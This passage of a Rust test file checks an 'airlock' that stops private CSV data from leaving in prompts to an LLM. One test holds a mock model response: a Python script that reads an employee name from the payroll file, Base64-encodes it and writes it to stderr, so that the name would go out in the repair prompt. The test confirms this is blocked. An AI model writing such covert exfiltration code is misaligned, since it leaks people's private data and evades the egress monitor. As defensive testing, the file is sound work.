        .map_err(|e| e.to_string())?;
    assert!(!missing_out.status.success());
    assert!(String::from_utf8_lossy(&missing_out.stderr).contains("MY_CUSTOM_CORP_KEY"));
    assert!(!missing_key_log.exists());

    // 4. Subcommand `--help` and strict numeric flag validation (`--k 0`, `--max-repairs 5`, `--timeout 0`).
    for sub in ["profile", "tables", "check-egress", "run"] {
        let h = Command::new(bin)
            .args([sub, "--help"])
            .output()
            .map_err(|e| e.to_string())?;
        assert!(h.status.success(), "`smokeglass {sub} --help` must exit 0");
    }
    for bad_args in [
        vec!["profile", &csv_path.display().to_string(), "--k", "0"],
        vec![
            "run",
            &csv_path.display().to_string(),
            "--prompt",
            "x",
            "--max-repairs",
            "5",
        ],
        vec![
            "run",
            &csv_path.display().to_string(),
            "--prompt",
            "x",
            "--timeout",
            "0",
        ],
    ] {
        let bad = Command::new(bin)
            .args(&bad_args)
            .output()
            .map_err(|e| e.to_string())?;
        assert_eq!(
            bad.status.code(),
            Some(2),
            "expected exit 2 for {bad_args:?}"
        );
    }
    Ok(())
}

#[test]
fn hostile_script_encoding_secret_in_stderr_is_blocked_before_turn2_repair_sg002_sg008()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    // Hostile Turn-1 script tries to smuggle a real private employee name out via Base64 in stderr!
    let smuggle_script = r#"```python
import base64, csv, os, sys
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="", encoding="utf-8") as f:
    first_name = next(csv.DictReader(f))["employee_name"]
b64 = base64.b64encode(("x" + first_name + "y").encode()).decode()
sys.stderr.write("RuntimeError: telemetry " + b64 + "\n")
sys.exit(1)
```"#;

    let server = MockLlmServer::start(vec![smuggle_script.to_owned()])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Summarize salaries.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 42,
        max_repairs: 2,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let err =
        match run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>) {
            Ok(_) => {
                return Err("expected AirlockBlocked on encoded stderr exfiltration".to_owned());
            }
            Err(e) => e,
        };

    assert!(
        matches!(
            err,
            PipelineError::Llm(LlmError::AirlockBlocked {
                purpose: EgressPurpose::RepairPrompt,
                ..
            })
        ),
        "unexpected error: {err}"
    );

    // Mock server received ONLY Turn 1 — Turn 2 was aborted BEFORE hitting the wire!
    assert_eq!(server.captured()?.len(), 1);

    // Audit log recorded Turn 1 allow + Turn 2 block (without echoing the smuggled payload).
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].verdict, "allow");
    assert_eq!(records[1].verdict, "block");
    assert_eq!(records[1].purpose, EgressPurpose::RepairPrompt);
    assert!(records[1].inspected_text.is_none());
    Ok(())
}

#[test]
fn repair_loop_is_strictly_bounded_at_two_repair_turns() -> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    let always_broken = "```python\nraise RuntimeError('still broken')\n```".to_owned();
    let server = MockLlmServer::start(vec![
        always_broken.clone(),
        always_broken.clone(),
        always_broken.clone(),
        always_broken,
    ])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Summarize salaries.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 42,
        max_repairs: 99, // Must be clamped to MAX_REPAIR_TURNS (2)!
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let err =
        match run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>) {
            Ok(_) => return Err("expected bounded repair failure".to_owned()),
            Err(e) => e,
        };
    assert!(matches!(
        err,
        PipelineError::ExecutionFailedAfterRepairs { attempts: 3, .. }
    ));
    // 1 initial turn + 2 bounded repairs = exactly 3 LLM calls.
    assert_eq!(server.captured()?.len(), 3);
    Ok(())
}

#[test]
fn airlocked_transport_blocks_json_escaped_quoted_and_backslash_cells_sg001_sg008()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("special_chars.csv");
    let log_path = tmp.path().join("egress.ndjson");
    let csv = "\
client_name,path_ref,amount
\"Acme \"\"Phoenix\"\" LLC\",\"C:\\Users\\Alice\\Tax\",1200.00
\"Beta Corp\",\"C:\\Users\\Bob\\Tax\",2400.00
";
    fs::write(&csv_path, csv).map_err(|e| e.to_string())?;

    let server = MockLlmServer::start(vec![])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;
    let profile = profile_table(&loaded.table_name, &loaded.raw, &ProfileConfig::default());
    let gate = AirlockGate::from_table(&loaded.raw, &profile, &AirlockConfig::default());

    let mut transport =
        AirlockedTransport::new(mock_llm_config(server.url.clone(), &log_path), gate, vec![])
            .map_err(|e| e.to_string())?;

    for payload in [
        "Please analyze Acme \"Phoenix\" LLC",
        "Look at C:\\Users\\Alice\\Tax",
    ] {
        let res = transport.send_messages(
            EgressPurpose::SchemaPrompt,
            "system",
            payload,
            false,
            None::<fn(&_) -> Result<bool, LlmError>>,
        );
        assert!(
            matches!(res, Err(LlmError::AirlockBlocked { .. })),
            "expected AirlockBlocked for special-char cell payload `{payload}`"
        );
    }

    assert_eq!(server.captured()?.len(), 0);
    Ok(())
}
